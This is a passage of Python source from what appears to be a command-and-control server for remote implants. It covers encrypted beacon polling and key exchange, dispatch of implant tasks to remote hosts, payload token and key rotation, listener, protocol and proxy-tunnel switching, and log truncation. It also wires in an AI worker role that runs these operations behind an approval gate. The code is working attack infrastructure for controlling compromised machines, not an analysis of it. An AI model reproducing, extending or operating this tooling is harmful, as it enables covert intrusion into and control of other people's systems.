                    seen = datetime.fromisoformat(str(beacon.get("last_seen", "")))
                    allow_rekey = (datetime.now(seen.tzinfo) - seen).total_seconds() > max(30.0, float(beacon.get("heartbeat_slow") or 600) * 2.0)
                except Exception:
                    allow_rekey = True
                if not allow_rekey:
                    raise RuntimeErrorBase("DH client public value changed")
                payload["rekey_count"] = int(payload.get("rekey_count", 0)) + 1
                payload["previous_client_pub"] = bound
                self.store.event("payload.rekeyed", {"payload_id": payload.get("id"), "beacon_id": payload.get("beacon_id")})
            if not bound or int(bound) != client_value:
                payload["client_pub"] = str(client_value)
                self._persist_active_payload(payload["token"], payload, self.payload_sources.get(payload["id"], ""))
            shared = pow(client_value, int(payload["dh_private"]), prime)
            return hashlib.sha256(
                str(shared).encode("ascii") + b"kx-v1" + str(payload.get("beacon_id", "")).encode("utf-8")
            ).digest()
        # Backward compatibility for payloads generated before DH support.
        return base64.b64decode(payload["key_b64"])

    POLL_CACHE_TTL = 60.0
    POLL_CACHE_MAX = 512

    def _poll_cache_get(self, key: tuple[str, str]) -> dict | None:
        now = time.time()
        with self._poll_cache_lock:
            cached = self._poll_cache.get(key)
            if cached and now - cached[0] <= self.POLL_CACHE_TTL:
                return cached[1]
            if cached:
                self._poll_cache.pop(key, None)
        return None

    def _poll_cache_put(self, key: tuple[str, str], response: dict) -> None:
        with self._poll_cache_lock:
            self._poll_cache[key] = (time.time(), response)
            if len(self._poll_cache) > self.POLL_CACHE_MAX:
                oldest = min(self._poll_cache.items(), key=lambda item: item[1][0])[0]
                self._poll_cache.pop(oldest, None)

    def transport_poll(self, request: dict) -> dict:
        kind = str(request.get("kind", ""))
        client_ip = str(request.get("_client_ip", ""))
        if kind == "onboard_register":
            return self.onboarding.register(request, client_ip=client_ip)
        if kind == "onboard_verify":
            return self.onboarding.verify(request, client_ip=client_ip)
        if kind == "onboard_online":
            return self.onboarding.online(request, client_ip=client_ip)
        if kind == "onetime_claim":
            return self._handle_onetime_claim(request)
        token = request.get("payload_token", "")
        payload = self._payload_for_token(token)
        key = self._payload_key(payload, str(request.get("client_pub", "")))
        sealed = base64.b64decode(request["data"])
        raw = open_seal(key, sealed, b"channel-in")
        inner = json.loads(raw.decode("utf-8"))
        request_id = str(inner.get("request_id") or "")
        if inner.get("kind") == "fork_provision":
            result = self.onboarding.provision_fork(payload)
            sealed_result = seal(key, json.dumps(result, ensure_ascii=False).encode("utf-8"), b"channel-out")
            return {"data": base64.b64encode(sealed_result).decode("ascii")}
        cache_key = (str(payload.get("token", token)), request_id) if request_id else None
        if payload.get("replay_protection"):
            now = time.time()
            sent_at = float(inner.get("sent_at", 0) or 0)
            nonce = str(inner.get("nonce", ""))
            if abs(now - sent_at) > 300 or not nonce:
                raise RuntimeErrorBase("poll timestamp invalid")
            with self._lock:
                self._seen_nonces = {key: value for key, value in self._seen_nonces.items() if now - value <= 600}
                if nonce in self._seen_nonces:
                    raise RuntimeErrorBase("poll replay detected")
                self._seen_nonces[nonce] = now
        beacon = self._touch_beacon(inner.get("beacon", {}), payload, inner.get("protocol", payload.get("protocol", "")), inner.get("heartbeat"), client_ip=str(request.get("_client_ip", "")))
        if cache_key:
            cached = self._poll_cache_get(cache_key)
            if cached is not None:
                return cached
        task_ack = [str(item) for item in (inner.get("task_ack") or []) if item]
        if task_ack:
            self.tasks.ack_tasks(payload["beacon_id"], task_ack)
        ack_results = []
        upgrade_requests = []
        for result in inner.get("results", []):
            task_id = result.get("task_id")
            if not task_id:
                continue
            result_id = result.get("result_id") or task_id
            try:
                if result.get("kind") == "result_chunk":
                    self.tasks.record_result_chunk(
                        task_id,
                        int(result.get("chunk_index", 0)),
                        int(result.get("chunk_total", 1)),
                        str(result.get("chunk_b64", "")),
                        str(result.get("chunk_hash", "")),
                        beacon_id=str(payload.get("beacon_id", "")),
                    )
                else:
                    data = result.get("data")
                    self.tasks.record_result(
                        task_id,
                        output=str(result.get("output", "")),
                        error=str(result.get("error", "")),
                        data=data,
                        beacon_id=str(payload.get("beacon_id", "")),
                    )
                    if isinstance(data, dict) and isinstance(data.get("upgrade"), dict):
                        upgrade_requests.append(data["upgrade"])
                ack_results.append(result_id)
            except Exception as exc:
                # A malformed result must not abort the whole poll/claim cycle.
                # Try to turn it into a task-level failure and always ACK it so
                # the beacon does not retry the same poison payload forever.
                try:
                    self.tasks.record_result(
                        task_id,
                        output="",
                        error=f"invalid result payload: {exc}",
                        data=None,
                        beacon_id=str(payload.get("beacon_id", "")),
                    )
                except Exception:
                    pass
                ack_results.append(result_id)
        concurrency = max(1, min(int(beacon.get("max_concurrent_tasks", 8)), 64))
        active_tasks = max(0, int(beacon.get("active_tasks", 0) or 0))
        limit = min(4, max(0, concurrency - active_tasks))
        tasks = self.tasks.claim_tasks(payload["beacon_id"], limit=limit) if limit > 0 else []
        auto_mode = self.tasks.auto_mode(payload["beacon_id"])
        response = {
            "kind": "poll_result",
            "request_id": request_id,
            "ack_results": ack_results,
            "tasks": tasks,
            "dispatch_count": len(tasks),
            "auto_mode": auto_mode,
            "server_time": now_iso(),
        }
        if auto_mode:
            response["interval_hint"] = 1
        valid_upgrades = []
        for upgrade in upgrade_requests:
            try:
                validated = self._validate_payload_upgrade(upgrade, str(payload.get("token", "")))
                valid_upgrades.append((upgrade, validated))
            except Exception:
                continue
        if valid_upgrades:
            response["upgrade_apply"] = True
        sealed_response = seal(key, json.dumps(response, ensure_ascii=False).encode("utf-8"), b"channel-out")
        response_outer = {"data": base64.b64encode(sealed_response).decode("ascii")}
        if cache_key:
            self._poll_cache_put(cache_key, response_outer)
        # The response above is sealed with the old key. Only after it is
        # sealed do we rotate the active payload token/key on the server.
        for upgrade, validated in valid_upgrades:
            self._apply_payload_upgrade(payload, upgrade, validated)
        return response_outer

    @staticmethod
    def _validate_payload_upgrade(upgrade: dict, old_token: str) -> tuple[str, bytes | None]:
        if not isinstance(upgrade, dict):
            raise RuntimeErrorBase("invalid payload upgrade")
        new_token = str(upgrade.get("token") or old_token)
        if not PAYLOAD_TOKEN_RE.fullmatch(new_token):
            raise RuntimeErrorBase("invalid payload upgrade token")
        key_value = upgrade.get("key")
        raw_key = None
        if key_value:
            try:
                raw_key = base64.b64decode(str(key_value), validate=True)
            except Exception as exc:
                raise RuntimeErrorBase("invalid payload upgrade key") from exc
            if len(raw_key) != 32:
                raise RuntimeErrorBase("payload upgrade key must be 32 bytes")
        if upgrade.get("protocol") and str(upgrade["protocol"]).lower() not in {"tcp", "udp", "http", "https", "dns"}:
            raise RuntimeErrorBase("invalid payload upgrade protocol")
        if "port" in upgrade:
            try:
                port = int(upgrade["port"])
            except (TypeError, ValueError) as exc:
                raise RuntimeErrorBase("invalid payload upgrade port") from exc
            if port < 1 or port > 65535:
                raise RuntimeErrorBase("invalid payload upgrade port")
        return new_token, raw_key

    def _apply_payload_upgrade(self, payload: dict, upgrade: dict, validated=None) -> None:
        old_token = str(payload.get("token", ""))
        try:
            new_token, raw_key = validated if validated is not None else self._validate_payload_upgrade(upgrade, old_token)
        except RuntimeErrorBase:
            return
        updated = dict(payload)
        if raw_key is not None:
            updated["key_b64"] = base64.b64encode(raw_key).decode("ascii")
            updated.pop("dh_prime", None)
            updated.pop("dh_private", None)
            updated.pop("dh_server_pub", None)
            updated.pop("client_pub", None)
        if upgrade.get("protocol"):
            updated["protocol"] = str(upgrade["protocol"]).lower()
        if upgrade.get("host"):
            updated["host"] = str(upgrade["host"])
        if upgrade.get("url"):
            try:
                parsed = urllib.parse.urlsplit(str(upgrade["url"]))
                if parsed.hostname:
                    updated["host"] = parsed.hostname
                if parsed.port:
                    updated["port"] = int(parsed.port)
            except Exception:
                pass
        if upgrade.get("port"):
            try:
                updated["port"] = int(upgrade["port"])
            except Exception:
                pass
        updated["token"] = new_token
        try:
            self._persist_active_payload(new_token, updated, self.payload_sources.get(payload.get("id"), ""))
        except Exception:
            return
        if new_token != old_token:
            self.active_payloads.pop(old_token, None)
            try:
                old_path = (self.settings.runtime_dir / "active_payloads" / f"{old_token}.json").resolve()
                if old_path.is_relative_to((self.settings.runtime_dir / "active_payloads").resolve()):
                    old_path.unlink(missing_ok=True)
            except OSError:
                pass
        self.active_payloads[new_token] = updated
        self.store.event("payload.upgraded", {"payload_id": payload.get("id"), "beacon_id": payload.get("beacon_id"), "token_changed": new_token != old_token, "key_changed": raw_key is not None})

    def payload_by_token(self, token: str) -> dict:
        return self._payload_for_token(token)

    def _beacon_status(self, record: dict) -> dict:
        item = dict(record)
        if item.get("removed"):
            item["status"] = "removed"
            return item
        try:
            seen = datetime.fromisoformat(str(item.get("last_seen", "")))
            age = (datetime.now(seen.tzinfo) - seen).total_seconds()
            slow = float(item.get("heartbeat_slow") or 600)
            if age > max(30.0, slow * 2.0):
                item["status"] = "offline"
        except Exception:
            if item.get("status") == "online" and not item.get("last_seen"):
                item["status"] = "offline"
        return item

    def _expire_stale_beacons(self) -> None:
        now = datetime.now().astimezone()
        for directory in self.store.list_dirs("beacons"):
            record = self.store.read_json(f"beacons/{directory.name}/beacon.json")
            if not record or record.get("removed"):
                continue
            try:
                seen = datetime.fromisoformat(str(record.get("last_seen", "")))
                if (now - seen).total_seconds() > 86400:
                    record["removed"] = True
                    record["removed_at"] = now_iso()
                    record["status"] = "removed"
                    self.store.write_json(f"beacons/{directory.name}/beacon.json", record)
                    self.store.event("beacon.expired", {"beacon_id": record.get("id"), "last_seen": record.get("last_seen")})
            except Exception:
                continue

    def _beacon_order(self) -> list[str]:
        record = self.store.read_json("beacon_order.json", default={"order": []})
        return [str(item) for item in record.get("order", [])]

    def list_beacons(self, include_removed: bool = False) -> list[dict]:
        self._expire_stale_beacons()
        out = []
        for directory in self.store.list_dirs("beacons"):
            record = self.store.read_json(f"beacons/{directory.name}/beacon.json")
            if record:
                if record.get("removed") and not include_removed:
                    continue
                out.append(self._beacon_status(record))
        order = self._beacon_order()
        order_index = {beacon_id: index for index, beacon_id in enumerate(order)}
        def first_seen_timestamp(item):
            try:
                return datetime.fromisoformat(str(item.get("first_seen") or "")).timestamp()
            except Exception:
                # Legacy records without first_seen must not fall back to
                # last_seen here: last_seen changes on every heartbeat and
                # would make unlisted rows move while an operator is watching.
                return 0.0
        # Newly discovered Beacons that are not in the saved manual order are
        # shown first, newest discovery first. Use first_seen, not last_seen,
        # so heartbeats never reorder rows. Once an operator drags them into
        # the saved order, the existing manual ordering is preserved.
        out.sort(key=lambda item: (
            0 if item.get("id") not in order_index else 1,
            -first_seen_timestamp(item) if item.get("id") not in order_index else order_index[item.get("id")],
            str(item.get("id", "")),
        ))
        return out

    def get_beacon(self, beacon_id: str) -> dict:
        record = self.store.read_json(f"beacons/{beacon_id}/beacon.json")
        if not record:
            raise RuntimeErrorBase(f"beacon not found: {beacon_id}")
        return self._beacon_status(record)

    # ------------------------------------------------------------------
    # Client actions
    # ------------------------------------------------------------------
    async def handle_action(self, action: str, args: dict | None = None, actor: str = "human", origin: str = "web", note: str = "") -> dict:
        args = args or {}
        note = str(note or "").strip()
        if actor not in {"human", "ai", "ai_approval"}:
            return {"status": "error", "error": "unknown actor role"}
        if action in APPROVAL_DECISION_ACTIONS and actor not in {"human", "ai_approval"}:
            return {"status": "error", "error": "approval token required for approval decisions"}
        # Humans always bypass approval policy. AI worker and AI approver
        # actions are evaluated against the granular approval mode, read-only
        # toggles, allowed action list and allowed plugin list. Approval
        # decision APIs are role-checked above and exempt from re-approval.
        if actor in {"ai", "ai_approval"} and action not in APPROVAL_DECISION_ACTIONS:
            if action not in KNOWN_ACTIONS:
                return {"status": "error", "error": "unknown action"}
            decision = self.approval_decision(action, args)
            if decision.get("requires_approval"):
                try:
                    arg_size = len(json.dumps(args or {}, ensure_ascii=False).encode("utf-8"))
                except Exception:
                    return {"status": "error", "error": "args must be JSON-serializable"}
                if arg_size > 128 * 1024:
                    return {"status": "error", "error": "approval args exceed 128KB limit"}
                if len(self._list_approvals(status="pending")) >= 200:
                    return {"status": "error", "error": "too many pending approvals"}
                if not note:
                    return {"status": "error", "error": "AI write operations require a non-empty note for approval review"}
                approval = self._create_approval(action, args, actor, note=note)
                return {"status": "approval_required", "approval": approval}
        try:
            result = await self._dispatch(action, args, actor=actor)
            self.store.event("action.completed", {"action": action, "args": args, "actor": actor, "origin": origin}, actor=actor)
            return {"status": "ok", "data": result}
        except Exception as exc:
            self.store.event("action.failed", {"action": action, "args": args, "error": str(exc), "actor": actor, "origin": origin}, actor=actor)
            return {"status": "error", "error": str(exc) or "operation failed"}

    def ui_snapshot(self, actor: str = "human") -> dict:
        """Return one compact dashboard payload instead of many list actions."""
        beacons = []
        beacon_fields = (
            "id", "hostname", "username", "remote_ip", "client_ip", "platform", "protocol",
            "heartbeat_interval", "status", "first_seen", "last_seen", "note", "stashed", "removed",
        )
        for item in self.list_beacons():
            beacons.append({key: item[key] for key in beacon_fields if key in item})
        listeners = self.listeners.list()
        task_summary = self.tasks.summary()
        approval_counts = {"pending": 0, "approved": 0, "rejected": 0, "failed": 0, "processed": 0, "total": 0}
        for path in self.store.list_files("approvals", "*.json"):
            record = self.store.read_json(f"approvals/{path.name}", default={}) or {}
            if not record:
                continue
            approval_counts["total"] += 1
            approval_status = str(record.get("status") or "")
            if approval_status in approval_counts:
                approval_counts[approval_status] += 1
            if approval_status in {"approved", "rejected", "failed"}:
                approval_counts["processed"] += 1
        pending_approvals = approval_counts["pending"]
        total_approvals = approval_counts["total"]
        plugins = self.plugins.list(compact=True)
        from .access_log import AccessLog
        transfer_events = AccessLog(self.settings.runtime_dir / "data_plane" / "access_log.jsonl").recent_transfers(limit=20)
        if actor != "human":
            for event in transfer_events:
                event.pop("path", None)
                event["redacted"] = True
        server = {
            "workdir": str(self.settings.workdir),
            "approval_mode": self.approval_mode,
            "beacons": len(beacons),
            "listeners": len(listeners),
            "tasks": int(task_summary.get("total", 0)),
            "protocols": self.listeners.protocols(),
            "plugins": len(plugins),
            "data_plane": self.data_plane.get(),
        }
        return {
            "server": server,
            "beacons": beacons,
            "listeners": listeners,
            "tasks": task_summary,
            "approvals": {
                "pending": pending_approvals,
                "total": total_approvals,
                "approved": approval_counts["approved"],
                "rejected": approval_counts["rejected"],
                "failed": approval_counts["failed"],
                "processed": approval_counts["processed"],
            },
            "plugins": plugins,
            "groups": self._list_groups(),
            "default_group": self._get_default_group(),
            "global_auto": {"tasks": self._global_auto_tasks()},
            "transfer_events": transfer_events,
            "server_time": now_iso(),
        }

    def _ai_action_item(self, name: str, *, detail: bool = False) -> dict | None:
        spec = get_action_spec(name)
        if not spec:
            return None
        read_only = name in READ_ONLY_ACTIONS
        approval_decision = name in APPROVAL_DECISION_ACTIONS
        item = {
            "name": name,
            "category": spec.get("category", ""),
            "summary": spec.get("summary", ""),
            "args": spec.get("args", []),
            "example": spec.get("example", {}),
            "returns": spec.get("returns", ""),
            "notes": spec.get("notes", ""),
            "read_only": read_only,
            "requires_approval_for_ai": bool(self.approval_decision(name, spec.get("example") or {}).get("requires_approval")),
            "approval_decision_only_roles": ["human", "ai_approval"] if approval_decision else [],
        }
        if detail:
            example = {"action": name, "args": dict(spec.get("example") or {})}
            if not read_only and not name.startswith("approval."):
                example["note"] = "简明说明操作目的和预期结果"
            item["request_example"] = example
            item["related_actions"] = related_actions(name)
            return item
        return {
            "name": name,
            "category": item["category"],
            "summary": item["summary"],
            "arg_names": [arg.get("name") for arg in item["args"]],
            "read_only": read_only,
            "requires_approval_for_ai": item["requires_approval_for_ai"],
            "approval_decision_only_roles": item["approval_decision_only_roles"],
        }

    def _ai_plugin_summary(self, meta: dict) -> dict:
        help_data = meta.get("help") or {}
        kind = str(meta.get("kind") or "")
        name = str(meta.get("name") or "")
        commands = list(meta.get("commands") or [])
        if kind == "implant":
            call_via = "task.create"
        elif kind == "transport":
            call_via = "listener.create"
        elif kind == "server" and name.startswith("onboard"):
            call_via = "onboard.rules.add"
        elif kind == "server" and "server.report" in commands:
            call_via = "server.report"
        else:
            call_via = "server.report" if kind == "server" else "task.create"
        return {
            "name": name,
            "identifier": name,
            "display_name": meta.get("display_name") or name,
            "kind": kind,
            "platform": meta.get("platform") or "all",
            "commands": commands,
            "call_via": call_via,
            "risk": meta.get("risk") or "R1",
            "summary": help_data.get("summary") or "",
            "usage": help_data.get("usage") or "",
            "error": meta.get("error") or "",
        }

    @staticmethod
    def _plugin_matches_query(meta: dict, query: str) -> bool:
        needle = str(query or "").strip().lower()
        if not needle:
            return True
        help_data = meta.get("help") or {}
        haystack = " ".join([
            str(meta.get("name") or ""),
            str(meta.get("display_name") or ""),
            " ".join(str(item) for item in (meta.get("commands") or [])),
            str(help_data.get("summary") or ""),
            str(help_data.get("usage") or ""),
            str(meta.get("description") or ""),
        ]).lower()
        return needle in haystack

    def _ai_plugin_tools(self, args: dict, *, summaries_only: bool = True) -> list[dict]:
        kind = str(args.get("kind") or "").strip().lower()
        platform = str(args.get("platform") or "").strip().lower()
        query = str(args.get("query") or args.get("name") or "").strip()
        try:
            limit = max(1, min(500, int(args.get("limit", 200) or 200)))
        except (TypeError, ValueError):
            limit = 200
        out = []
        for meta in self.plugins.list(kind=kind if kind in {"implant", "server", "transport"} else None):
            meta_platform = str(meta.get("platform") or "all").lower()
            if platform and platform not in {"all"} and meta_platform not in {platform, "all"}:
                continue
            if not self._plugin_matches_query(meta, query):
                continue
            out.append(self._ai_plugin_summary(meta) if summaries_only else meta)
            if len(out) >= limit:
                break
        return out

    def _ai_plugin_detail_candidates(self, name: str, platform: str = "", kind: str = "") -> list[dict]:
        needle = str(name or "").strip().replace("\\", "/").lower()
        if needle.endswith(".py"):
            needle = needle[:-3]
        platform = str(platform or "").strip().lower()
        kind = str(kind or "").strip().lower()
        scored = []
        for meta in self.plugins.list(kind=kind if kind in {"implant", "server", "transport"} else None):
            meta_platform = str(meta.get("platform") or "all").lower()
            if platform and platform not in {"all"} and meta_platform not in {platform, "all"}:
                continue
            full_name = str(meta.get("name") or "").lower()
            base_name = full_name.split("/")[-1]
            commands = [str(item).lower() for item in (meta.get("commands") or [])]
            aliases = set(commands) | {base_name, full_name}
            for cmd in commands:
                if len(cmd) > 1 and cmd[0] in {"l", "w"}:
                    aliases.add(cmd[1:])
            score = 0
            if needle in {full_name, base_name}:
                score = 100
            elif needle in aliases:
                score = 85
            elif needle and (needle in full_name or needle in base_name or any(needle in cmd for cmd in commands)):
                score = 50
            if score:
                scored.append((score, meta_platform != platform, len(full_name), meta))
        if not scored:
            return []
        top_score = max(item[0] for item in scored)
        # Exact identifier matches win over substring matches so an exact
        # plugin name never returns unrelated prefixes such as lkilltask.
        scored = [item for item in scored if item[0] == top_score]
        scored.sort(key=lambda item: (-item[0], item[1], item[2]))
        return [item[3] for item in scored]

    def _ai_feature_summary(self, item: dict) -> dict:
        return {
            "id": item["id"],
            "title": item["title"],
            "area": item["area"],
            "summary": item["summary"],
            "access": item["access"],
            "actions": list(item.get("actions") or []),
            "plugins": list(item.get("plugins") or []),
        }

    def _ai_feature_detail(self, item: dict) -> dict:
        result = dict(item)
        result["local_only"] = item.get("access") == "web_local"
        result["related_actions"] = [
            {
                "name": name,
                "summary": (ACTION_SPECS.get(name) or {}).get("summary", ""),
                "read_only": name in READ_ONLY_ACTIONS,
            }
            for name in (item.get("actions") or [])
            if name in ACTION_SPECS
        ]
        result["next"] = "Use ai.help.get {action:<name>} for exact args and examples; use ai.help.tools {category:\"plugin_tools\"} for target plugins."
        return result

    def _ai_help_categories(self) -> dict:
        plugin_metas = self.plugins.list(compact=True)
        categories = []
        for item in AI_CATEGORIES:
            row = dict(item)
            if item["id"] == "features":
                row["action_count"] = 0
                row["feature_count"] = len(FEATURE_SPECS)
                row["example_features"] = list(FEATURE_IDS)[:5]
                row["suggested_query"] = {"category": "features"}
            elif item.get("virtual"):
                row["plugin_count"] = len(plugin_metas)
                row["action_count"] = 0
                row["suggested_query"] = {"category": "plugin_tools", "platform": "linux"}
            else:
                names = [name for name in ACTION_NAMES if ACTION_SPECS[name].get("category") == item["id"]]
                row["action_count"] = len(names)
                row["example_actions"] = names[:4]
                row["suggested_query"] = {"category": item["id"]}
            categories.append(row)
        return {
            "categories": categories,
            "counts": {
                "actions": len(ACTION_NAMES),
                "plugins": len(plugin_metas),
                "features": len(FEATURE_SPECS),
                "categories": len(categories),
            },
            "usage": {
                "list_tools": "ai.help.tools {\"category\":\"proxy\"}",
                "search": "ai.help.tools {\"query\":\"socks\"}",
                "features": "ai.help.tools {\"category\":\"features\"}",
                "feature_get": "ai.help.get {\"feature\":\"proxy-c2-tunnel\"}",
                "plugin_tools": "ai.help.tools {\"category\":\"plugin_tools\",\"platform\":\"linux\",\"query\":\"socks\"}",
                "detail": "ai.help.get {\"name\":\"proxy.config.set\"} or ai.help.get {\"plugin\":\"socksd\",\"platform\":\"linux\"}",
            },
        }

    def _ai_help_tools(self, args: dict) -> dict:
        category = str(args.get("category") or "").strip()
        query = str(args.get("query") or "").strip()
        platform = str(args.get("platform") or "").strip()
        kind = str(args.get("kind") or "").strip()
        try:
            limit = max(1, min(500, int(args.get("limit", 200) or 200)))
        except (TypeError, ValueError):
            limit = 200
        if not category and not query and not platform and not kind:
            return self._ai_help_categories()
        actions = []
        plugins = []
        features = []
        if category == "plugin_tools" or (not category and (platform or kind)):
            plugins = self._ai_plugin_tools({"query": query, "platform": platform, "kind": kind, "limit": limit})
        elif category == "features":
            matched = [item for item in FEATURE_SPECS.values() if feature_matches_query(item, query)]
            features = [self._ai_feature_summary(item) for item in matched[:limit]]
        elif category:
            if not get_category(category):
                raise RuntimeErrorBase(f"unknown help category: {category}")
            names = [name for name in ACTION_NAMES if ACTION_SPECS[name].get("category") == category]
            if query:
                q = query.lower()
                names = [name for name in names if q in (name + " " + ACTION_SPECS[name].get("summary", "") + " " + " ".join(arg.get("name", "") for arg in ACTION_SPECS[name].get("args", []))).lower()]
                features = [self._ai_feature_summary(item) for item in FEATURE_SPECS.values() if feature_matches_query(item, query)][:limit]
            actions = [self._ai_action_item(name) for name in names[:limit]]
        else:
            q = query.lower()
            names = [
                name for name in ACTION_NAMES
                if q in (name + " " + ACTION_SPECS[name].get("summary", "") + " " + ACTION_SPECS[name].get("category", "") + " " + " ".join(arg.get("name", "") for arg in ACTION_SPECS[name].get("args", []))).lower()
            ]
            actions = [self._ai_action_item(name) for name in names[:limit]]
            plugin_limit = max(1, limit - len(plugins))
            plugins = self._ai_plugin_tools({"query": query, "platform": platform, "kind": kind, "limit": plugin_limit})
            features = [self._ai_feature_summary(item) for item in FEATURE_SPECS.values() if feature_matches_query(item, query)][:limit]
        resolved_category = get_category(category) if category else None
        return {
            "category": category,
            "category_title": (resolved_category or {}).get("title", ""),
            "query": query,
            "actions": actions,
            "plugins": plugins,
            "features": features,
            "counts": {"actions": len(actions), "plugins": len(plugins), "features": len(features)},
            "next": "Use ai.help.get with name/action for full action args and examples, feature for a workflow guide, or plugin+platform for full plugin help.",
        }

    def _ai_help_get(self, args: dict) -> dict:
        raw_name = str(args.get("name") or "").strip()
        action_name = str(args.get("action") or "").strip()
        feature_name = str(args.get("feature") or "").strip()
        plugin_name = str(args.get("plugin") or "").strip()
        platform = str(args.get("platform") or "").strip()
        kind = str(args.get("kind") or "").strip()
        candidates = []
        if action_name:
            candidates.append(action_name)
        if raw_name and raw_name in ACTION_SPECS:
            candidates.append(raw_name)
        for name in candidates:
            item = self._ai_action_item(name, detail=True)
            if item:
                return {"found": True, "type": "action", "item": item}
        for candidate in (feature_name, raw_name):
            if not candidate:
                continue
            feature = get_feature_spec(candidate)
            if feature:
                return {"found": True, "type": "feature", "item": self._ai_feature_detail(feature)}
        plugin_query = plugin_name or (raw_name if not feature_name else "")
        if plugin_query:
            matches = self._ai_plugin_detail_candidates(plugin_query, platform=platform, kind=kind)
            if len(matches) == 1:
                meta = matches[0]
                detail = self.plugins.help_detail(str(meta.get("kind") or "implant"), str(meta.get("name") or ""))
                help_data = detail.get("help") or {}
                item = {
                    "name": meta.get("name"),
                    "display_name": meta.get("display_name") or meta.get("name"),
                    "kind": meta.get("kind"),
                    "platform": meta.get("platform") or "all",
                    "commands": list(meta.get("commands") or []),
                    "risk": meta.get("risk") or "R1",
                    "summary": help_data.get("summary") or "",
                    "usage": help_data.get("usage") or "",
                    "args": help_data.get("args") or [],
                    "examples": help_data.get("examples") or [],
                    "notes": help_data.get("notes") or "",
                    "quick": help_data.get("quick") or [],
                    "help_source": detail.get("help_source") or "auto",
                    "dispatch_example": {
                        "action": "task.create",
                        "args": {"beacon_id": "beacon_xxx", "plugin": str((meta.get("commands") or [meta.get("name")])[0]), "args": {}},
                    },
                }
                return {"found": True, "type": "plugin", "item": item}
            if len(matches) > 1:
                return {
                    "found": True,
                    "type": "plugin_matches",
                    "multiple": True,
                    "matches": [self._ai_plugin_summary(meta) for meta in matches[:20]],
                    "hint": "Multiple platform variants matched. Pass platform=linux/windows or exact plugin name to ai.help.get.",
                }
        # Suggestions when nothing matched.
        needle = (plugin_query or feature_name or action_name or raw_name).lower()
        action_suggestions = [name for name in ACTION_NAMES if needle and needle in name.lower()][:10]
        feature_suggestions = [item["id"] for item in FEATURE_SPECS.values() if feature_matches_query(item, needle)][:10]
        plugin_suggestions = [item["name"] for item in self._ai_plugin_tools({"query": needle, "platform": platform, "kind": kind, "limit": 10})]
        return {
            "found": False,
            "query": plugin_query or feature_name or action_name or raw_name,
            "action_suggestions": action_suggestions,
            "feature_suggestions": feature_suggestions,
            "plugin_suggestions": plugin_suggestions,
            "hint": "Use ai.help.tools to discover action/plugin/feature names by category or query.",
        }

    async def _dispatch(self, action: str, args: dict, actor: str = "human") -> Any:
        if action == "ui.snapshot":
            return self.ui_snapshot(actor=actor)
        if action == "ai.help.categories":
            return self._ai_help_categories()
        if action == "ai.help.tools":
            return self._ai_help_tools(args)
        if action == "ai.help.get":
            return self._ai_help_get(args)
        if action == "server.status":
            return {
                "workdir": str(self.settings.workdir),
                "token_file": str(self.settings.token_file),
                "approval_mode": self.approval_mode,
                "beacons": len(self.list_beacons()),
                "listeners": len(self.listeners.list()),
                "tasks": len(self.tasks.list_tasks(limit=1000)),
                "protocols": self.listeners.protocols(),
                "plugins": len(self.plugins.list()),
                "data_plane": self.data_plane.get(),
            }
        if action == "maintenance.cleanup":
            import shutil
            keep_days = max(0, int(args.get("keep_days", 7)))
            now = time.time()
            result = {"events_removed": 0, "payloads_removed": 0, "downloads_removed": 0, "logs_truncated": 0, "reservations_removed": 0, "registrations_removed": 0}
            result["reservations_removed"] = self.file_manager.store.prune_reservations()
            result["registrations_removed"] = self.onboarding.cleanup_stale()
            events_dir = self.settings.data_dir / "events"
            cutoff = now - keep_days * 86400
            for path in events_dir.glob("*.jsonl"):
                try:
                    if path.stat().st_mtime < cutoff:
                        path.unlink()
                        result["events_removed"] += 1
                except OSError:
                    pass
            for token, record in list(self.active_payloads.items()):
                expires_at = float(record.get("expires_at") or 0)
                if record.get("revoked") or (expires_at and expires_at <= now):
                    self.active_payloads.pop(token, None)
                    try:
                        (self.settings.runtime_dir / "active_payloads" / f"{token}.json").unlink(missing_ok=True)
                    except OSError:
                        pass
                    result["payloads_removed"] += 1
            chunk_root = self.settings.runtime_dir / "upload_chunks"
            if chunk_root.exists():
                for path in chunk_root.iterdir():
                    try:
                        if path.is_dir() and path.stat().st_mtime < now - 86400:
                            shutil.rmtree(path, ignore_errors=True)
                    except OSError:
                        pass
            downloads = self.settings.runtime_dir / "onboarding_downloads"
            if downloads.exists():
                for path in downloads.iterdir():
                    try:
                        if path.is_file() and path.stat().st_mtime < now - 86400:
                            path.unlink()
                            result["downloads_removed"] += 1
                    except OSError:
                        pass
            self.store.event("maintenance.cleanup", result, actor="human")
            return result
        if action == "maintenance.logs.cleanup":
            if not bool(args.get("confirm", False)):
                raise RuntimeErrorBase("confirm=true is required for log cleanup")
            truncated = 0
            for path in (self.settings.logs_dir.glob("*.log") if self.settings.logs_dir.exists() else []):
                try:
                    with path.open("w", encoding="utf-8"):
                        pass
                    truncated += 1
                except OSError:
                    pass
            return {"logs_truncated": truncated}
        if action == "server.capabilities":
            return {
                "actions": sorted(KNOWN_ACTIONS),
                "read_only_actions": sorted(READ_ONLY_ACTIONS),
                "approval_mode": self.approval_mode,
                "approval_policy": self.approval_policy(),
                "approval_modes": [item["value"] for item in APPROVAL_MODES],
                "approval_exempt_prefix": "approval.",
                "help": {
                    "categories": "ai.help.categories",
                    "tools": "ai.help.tools",
                    "get": "ai.help.get",
                    "plugins": "plugin.list / plugin.help / plugin.help.get",
                    "usage": "Call ai.help.categories, then ai.help.tools for a category, then ai.help.get for exact args and examples. Use ai.help.tools category=plugin_tools for target plugin tools.",
                },
                "note": "Human token bypasses approval policy; AI worker token has the same control-plane operations as humans except approval decisions and is governed by approval mode plus granular read-only/action/plugin exceptions.",
                "roles": {
                    "human": "Web/local operator token; always allowed without approval.",
                    "ai": "AI worker token; full control-plane operation access subject to approval mode, read-only toggles, allowed actions and allowed plugins; cannot decide approvals.",
                    "ai_approval": "AI approval token; can approve/reject AI operations.",
                },
            }
        if action == "server.config.get":
            return {"approval_mode": self.approval_mode, "approval_policy": self.approval_policy()}
        if action == "server.config.set":
            mode = str(args.get("approval_mode", self.approval_mode))
            policy_keys = {"approval_policy", "allow_read_only_actions", "allow_read_only_plugins", "allowed_actions", "allowed_plugins"}
            if any(key in args for key in policy_keys):
                patch = args.get("approval_policy") if isinstance(args.get("approval_policy"), dict) else args
                return self.set_approval_policy(mode=mode, patch=patch)
            return {"approval_mode": self.set_approval_mode(mode), "approval_policy": self.approval_policy()}
        if action == "server.report":
            module = self.plugins.load_module("server", "server_report")
            handler = getattr(module, "handle", None)
            if not callable(handler):
                raise RuntimeErrorBase("server_report has no handle(runtime,args)")
